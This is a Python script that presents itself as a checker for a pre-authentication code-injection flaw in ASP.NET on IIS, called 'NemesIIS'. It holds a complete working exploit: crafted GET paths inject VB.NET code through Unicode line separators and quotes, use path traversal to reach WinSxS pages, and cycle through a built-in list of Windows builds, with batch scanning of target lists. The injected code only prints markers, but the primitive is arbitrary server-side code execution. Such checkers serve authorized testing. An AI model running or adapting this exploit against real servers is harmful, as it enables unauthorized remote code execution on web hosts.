#!/usr/bin/env python3
"""Checker for CVE-2026-142748 (NemesIIS): pre-authentication code injection
into classic ASP.NET on .NET Framework behind IIS.

Sends one crafted GET request per candidate WinSxS directory. When the injected
VB.NET runs, the response carries both:

    body    NEMESIIS-RCE:<machine name of the web server>
    header  X-NemesIIS: <nonce chosen by this script>

Either one is a hit. The body marker is written in two halves, so a server that
only echoes the request URL cannot produce it. The injected code starts no
process and runs nothing but these two markers.

Standard library only. One target or a file of targets, checked one after
another. For systems you are allowed to test.

Exit codes: 0 vulnerable (marker seen), 1 no marker seen, 2 usage or network
error.
"""

import argparse
import gzip
import io
import json
import re
import secrets
import socket
import ssl
import sys
import time
from urllib.parse import urlsplit

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C and U+201D open and close VB.NET string literals and
RQ = "%E2%80%9D"  # are legal in Windows file names, unlike the ASCII quote

HEADER = "X-NemesIIS"
MAX_RESPONSE = 1024 * 1024

_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)

# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
# Shape of the request tested on stock Server 2016 / 2019 / 2022 / 2025 by the
# dinosn PoC; keep the bytes unchanged unless a lab test shows a better shape.
VB_LINES = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + ("Write(System.Environment.MachineName)",)) + (
    "r.Headers(" + LQ + HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",  # both markers reach the client before the request is ended
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The name depends on the .NET Framework build and Windows version.
WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # Server 2019 in-box 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # Server 2016 in-box 4.6.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",  # Server 2022 in-box 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",  # Server 2025 in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",  # Windows 11 in-box 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2 installer
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8, Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2, Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1, Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7, Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2, Server 2012 R2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8, Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2, Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1, Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7, Server 2012
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2, Server 2012
)

SAFE_DIR = re.compile(r"\A[A-Za-z0-9_.-]{1,160}\Z")
SAFE_PREFIX = re.compile(r"\A(/[A-Za-z0-9._~-]+)*\Z")
HOSTNAME_IN_MARKER = rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})"
INTERIM = re.compile(rb"\AHTTP/\d(?:\.\d)? 1\d\d")
UNPRINTABLE = re.compile(r"[^\x20-\x7e]")
STATUS_LINE = re.compile(r"\AHTTP/\d(?:\.\d)? (\d{3})")


class CheckError(Exception):
    """A problem with the input or the network."""


def build_path(prefix, winsxs_dir, nonce):
    """The request path: a cookieless token, the injected VB.NET, then '...'
    traversal to a WinSxS page and the path/query confusion tail.

    The nonce is the value of the injected header and sits in the URL, so every
    attempt compiles a fresh page. That matters because the injected Shared Sub
    New runs once per compiled page."""
    lines = tuple(line.replace("{nonce}", nonce) for line in VB_LINES)
    return (
        prefix + "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def parse_target(value):
    """Returns (scheme, connect host, port, Host header value, path prefix)."""
    try:
        parts = urlsplit(value)
        port = parts.port
    except ValueError as error:
        raise CheckError("invalid target URL: %s" % error)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise CheckError("target must be an http(s) URL with a host, e.g. http://192.168.50.20")
    if parts.username is not None or parts.password is not None:
        raise CheckError("do not put credentials in the target URL")
    if parts.query or parts.fragment:
        raise CheckError("the target URL must not have a query string or fragment")
    prefix = parts.path.rstrip("/")
    if not SAFE_PREFIX.match(prefix):
        raise CheckError("the target path may only hold letters, digits, . _ ~ - and /")
    default = 443 if parts.scheme == "https" else 80
    port = port or default
    host = parts.hostname
    if ":" in host and not host.startswith("["):
        host = "[" + host + "]"
    host_header = host if port == default else "%s:%d" % (host, port)
    return parts.scheme, parts.hostname, port, host_header, prefix


def parse_endpoint(value, default_port):
    """host[:port] -> (host, port)."""
    try:
        parts = urlsplit("//" + value)
        host, port = parts.hostname, parts.port
    except ValueError:
        host, port = None, None
    if not host or any(ch.isspace() for ch in value):
        raise CheckError("expected host[:port], got %r" % value)
    return host, port or default_port


def build_request(host_header, path):
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + host_header + "\r\n"
        "User-Agent: nemesiis-checker/1.0\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    )
    try:
        return request.encode("ascii")
    except UnicodeEncodeError:
        raise CheckError("the generated request is not ASCII")


def open_stream(target, proxy, timeout, insecure):
    """Returns an open socket: direct, or through an HTTP proxy (CONNECT for TLS)."""
    scheme, host, port, _, _ = target
    if not proxy:
        sock = socket.create_connection((host, port), timeout=timeout)
    else:
        sock = socket.create_connection(proxy, timeout=timeout)
    try:
        if proxy and scheme == "https":
            sock.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                          % (host, port, host, port)).encode("ascii"))
            reply = b""
            while b"\r\n\r\n" not in reply and len(reply) < 8192:
                chunk = sock.recv(4096)
                if not chunk:
                    raise CheckError("proxy closed the connection during CONNECT")
                reply += chunk
            fields = reply.split(b"\r\n", 1)[0].split()
            if len(fields) < 2 or fields[1] != b"200":
                raise CheckError("proxy refused CONNECT: %r"
                                 % reply.split(b"\r\n", 1)[0][:60].decode("latin-1"))
        if scheme == "https":
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            return context.wrap_socket(sock, server_hostname=host)
        return sock
    except BaseException:
        sock.close()
        raise


def read_head(sock, deadline):
    """Returns (header block ending with CRLF CRLF, whatever was read after it)."""
    data = b""
    while True:
        pos = data.find(b"\r\n\r\n")
        if pos != -1:
            block = data[: pos + 4]
            if INTERIM.match(block):
                # A 1xx interim answer comes before the real one.
                data = data[pos + 4:]
                continue
            return block, data[pos + 4:]
        chunk = recv_before(sock, deadline)
        if not chunk:
            raise CheckError("the server closed the connection before sending headers")
        data += chunk
        if len(data) > 65536:
            raise CheckError("response headers exceed 64 KiB")


def recv_before(sock, deadline):
    """recv with the deadline as the latest return; b'' on timeout."""
    remaining = deadline - time.monotonic()
    if remaining <= 0:
        return b""
    sock.settimeout(remaining)
    try:
        return sock.recv(65536)
    except socket.timeout:
        return b""


def read_response(sock, deadline):
    head, data = read_head(sock, deadline)
    while len(data) < MAX_RESPONSE:
        chunk = recv_before(sock, deadline)
        if not chunk:
            break
        data += chunk
    return head + data[:MAX_RESPONSE]


def decode_chunked(body):
    out, rest = b"", body
    while True:
        line, sep, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return None
        if size == 0:
            return out
        if len(rest) < size + 2:
            return None
        out += rest[:size]
        rest = rest[size + 2:]


def parse_response(raw):
    """Returns (status text, header dict, body)."""
    head, _, body = raw.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n")
    status = lines[0].decode("latin-1")
    headers = {}
    for line in lines[1:]:
        name, sep, value = line.partition(b":")
        if sep:
            headers.setdefault(name.strip().lower().decode("latin-1"), []).append(
                value.strip().decode("latin-1"))
    codes = b" ".join(
        value.encode("latin-1") for value in headers.get("transfer-encoding", []))
    if b"chunked" in codes.lower():
        decoded = decode_chunked(body)
        if decoded is not None:
            return status, headers, decoded
    encodings = b" ".join(
        value.encode("latin-1") for value in headers.get("content-encoding", [])).lower()
    if b"gzip" in encodings:
        try:
            with gzip.GzipFile(fileobj=io.BytesIO(body)) as archive:
                return status, headers, archive.read(MAX_RESPONSE)
        except (OSError, EOFError):
            pass
    lengths = headers.get("content-length", [])
    if lengths:
        try:
            return status, headers, body[: int(lengths[-1])]
        except ValueError:
            pass
    return status, headers, body


def check(target, proxy, winsxs_dir, timeout, insecure, nonce):
    """Returns (result dict). result["vulnerable"] is the verdict."""
    _, _, _, host_header, prefix = target
    request = build_request(host_header, build_path(prefix, winsxs_dir, nonce))
    started = time.monotonic()
    sock = open_stream(target, proxy, timeout, insecure)
    try:
        sock.settimeout(timeout)
        sock.sendall(request)
        raw = read_response(sock, started + timeout * 4)
    finally:
        sock.close()
    status, headers, body = parse_response(raw)
    match = STATUS_LINE.match(status)
    code = match.group(1) if match else ""
    found = re.search(HOSTNAME_IN_MARKER, body)
    header_values = [value.strip() for value in headers.get(HEADER.lower(), [])]
    result = {
        "winsxs": winsxs_dir,
        "nonce": nonce,
        "status": UNPRINTABLE.sub("?", status[:80]) if match else "unparsed: %r" % status[:80],
        "code": code,
        "seconds": round(time.monotonic() - started, 2),
        "vulnerable": False,
        "evidence": None,
        "hostname": None,
    }
    if found:
        result.update(vulnerable=True, evidence="body",
                       hostname=found.group(1).decode("latin-1"))
    elif nonce in header_values:
        result.update(vulnerable=True, evidence="header")
    return result, raw


def printable(raw, limit):
    """Response text with anything not printable shown as an escape."""
    text = raw[:limit].decode("latin-1").translate(
        {c: "\\x%02x" % c for c in range(32) if c not in (9, 10, 13)} | {127: "\\x7f"})
    return text + ("\n[truncated]" if len(raw) > limit else "")


def run(args, value):
    """Checks one target. Returns a list of result dicts, one per attempt or a
    single entry holding "error" when the target could not be checked at all."""
    try:
        target = parse_target(value)
        proxy = parse_endpoint(args.proxy, 8080) if args.proxy else None
    except CheckError as error:
        return [{"target": value, "vulnerable": False, "error": str(error), "invalid": True}]
    names = args.winsxs or list(WINSXS_DIRS)
    for name in names:
        if not SAFE_DIR.match(name):
            raise CheckError("--winsxs may only hold letters, digits, . _ -: %r" % name)
    # With a list of targets, print one line per target unless asked for more.
    quiet = bool(args.file) and not args.verbose
    results, rejects, errors_in_a_row = [], 0, 0
    for name in dict.fromkeys(names):
        nonce = secrets.token_hex(4)
        try:
            result, raw = check(target, proxy, name, args.timeout, args.insecure, nonce)
        except (OSError, CheckError) as error:
            result = {"winsxs": name, "nonce": nonce, "status": None, "code": "", "vulnerable": False,
                      "evidence": None, "hostname": None, "error": str(error)}
            results.append(result)
            if not quiet and not args.json:
                print("winsxs=%s error=%r" % (name, str(error)))
            # A host that cannot be reached fails the same way on every name.
            errors_in_a_row += 1
            rejects = 0
            if errors_in_a_row >= 2:
                break
            continue
        errors_in_a_row = 0
        if args.verbose and not args.json:
            print(printable(raw, 4000))
        if not quiet and not args.json:
            if result["vulnerable"]:
                print("winsxs=%s status=%s VULNERABLE evidence=%s hostname=%r"
                      % (name, result["status"], result["evidence"], result["hostname"]))
            else:
                print("winsxs=%s status=%s not confirmed" % (name, result["status"]))
        results.append(result)
        if result["vulnerable"]:
            break
        # The patched build rejects the request itself, whatever the directory.
        # Two in a row, since one lone 400 was seen on live hosts that then passed.
        rejects = rejects + 1 if result["code"] == "400" else 0
        if rejects >= 2 and not args.all:
            if not quiet and not args.json:
                print("stopped: 400 on two names in a row; the patch rejects the request")
            break
    return results


def read_targets(path):
    """One target per line. Lines without a scheme get http://. # starts a comment."""
    targets = []
    with open(path, encoding="utf-8-sig") as source:
        for line in source:
            value = line.split("#", 1)[0].strip()
            if not value:
                continue
            if "://" not in value:
                value = "http://" + value
            # A trailing slash names the same site.
            targets.append(value.rstrip("/"))
    return list(dict.fromkeys(targets))


def summary(result):
    """One line for one target."""
    if result["vulnerable"]:
        hit = next(r for r in result["results"] if r["vulnerable"])
        return "VULNERABLE (%s, hostname %r, %d request(s))" % (
            hit["evidence"], hit["hostname"], len(result["results"]))
    if result["results"][0].get("invalid"):
        return "ERROR (%s)" % result["results"][0]["error"]
    answers = [r for r in result["results"] if "error" not in r]
    if not answers:
        return "NO RESPONSE (%d attempt(s), last: %s)" % (
            len(result["results"]), result["results"][-1]["error"])
    return "NOT CONFIRMED (%d request(s), last status %s)" % (
        len(result["results"]), answers[-1]["status"])


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) checker: one GET request per candidate "
                    "WinSxS directory; reports a hit when the injected VB.NET writes "
                    "NEMESIIS-RCE:<hostname> in the body or X-NemesIIS: <nonce> in the "
                    "headers. Exit 0 vulnerable, 1 no marker, 2 error. Authorized testing only.")
    parser.add_argument("--target", help="site URL, e.g. http://192.168.50.20 or https://lab.local/app")
    parser.add_argument("--file", "-f", metavar="PATH",
                        help="file of targets, one per line: a URL, or host[:port][/path] "
                             "taken as http://. Lines starting with # are comments")
    parser.add_argument("--winsxs", action="append",
                        help="exact WinSxS directory name holding default.aspx; repeatable, "
                             "replaces the built-in names")
    parser.add_argument("--all", action="store_true",
                        help="try every name even after the request is rejected twice")
    parser.add_argument("--proxy", help="HTTP proxy host[:port] (default port 8080), e.g. Burp")
    parser.add_argument("--timeout", type=float, default=15.0,
                        help="connect and socket timeout in seconds (default 15)")
    parser.add_argument("--insecure", action="store_true",
                        help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true",
                        help="print the requests instead of sending")
    parser.add_argument("--verbose", action="store_true",
                        help="print each response")
    parser.add_argument("--json", action="store_true", help="print one JSON object at the end")
    args = parser.parse_args(argv)
    if bool(args.target) == bool(args.file):
        parser.error("give exactly one of --target or --file")
    if args.timeout <= 0:
        parser.error("--timeout must be greater than 0")
    try:
        values = [args.target] if args.target else read_targets(args.file)
    except (OSError, UnicodeDecodeError) as error:
        print("error: cannot read the target file: %s" % error, file=sys.stderr)
        return 2
    if not values:
        print("error: the target file holds no targets", file=sys.stderr)
        return 2
    for name in args.winsxs or []:
        if not SAFE_DIR.match(name):
            print("error: --winsxs may only hold letters, digits, . _ -: %r" % name, file=sys.stderr)
            return 2
    try:
        if args.dry_run:
            nonce = secrets.token_hex(4)
            for value in values:
                _, _, _, host_header, prefix = parse_target(value)
                for name in dict.fromkeys(args.winsxs or WINSXS_DIRS):
                    print(build_request(host_header, build_path(prefix, name, nonce)).decode("ascii"))
            return 0
        reports = []
        for value in values:
            results = run(args, value)
            for result in results:
                result["target"] = value
            report = {"target": value, "vulnerable": any(r["vulnerable"] for r in results),
                      "summary": None, "results": results}
            report["summary"] = summary(report)
            reports.append(report)
            if not args.json and (len(values) > 1 or args.file):
                print("target=%s %s" % (value, report["summary"]))
    except (OSError, CheckError) as error:
        print("error: %s" % error, file=sys.stderr)
        return 2
    vulnerable = [r["target"] for r in reports if r["vulnerable"]]
    if args.json:
        print(json.dumps({"vulnerable": vulnerable, "targets": reports}, indent=1))
    elif len(values) > 1:
        print("\n%d target(s) checked, %d vulnerable" % (len(values), len(vulnerable)))
        for value in vulnerable:
            print("  " + value)
    if not any("error" not in r for report in reports for r in report["results"]):
        # No response at all from any attempt: nothing was actually tested.
        last = reports[-1]["results"][-1].get("error", "no attempt was made") if reports[-1]["results"] else "no attempt was made"
        print("error: no response from any target: %s" % last, file=sys.stderr)
        return 2
    return 0 if vulnerable else 1


if __name__ == "__main__":
    sys.exit(main())
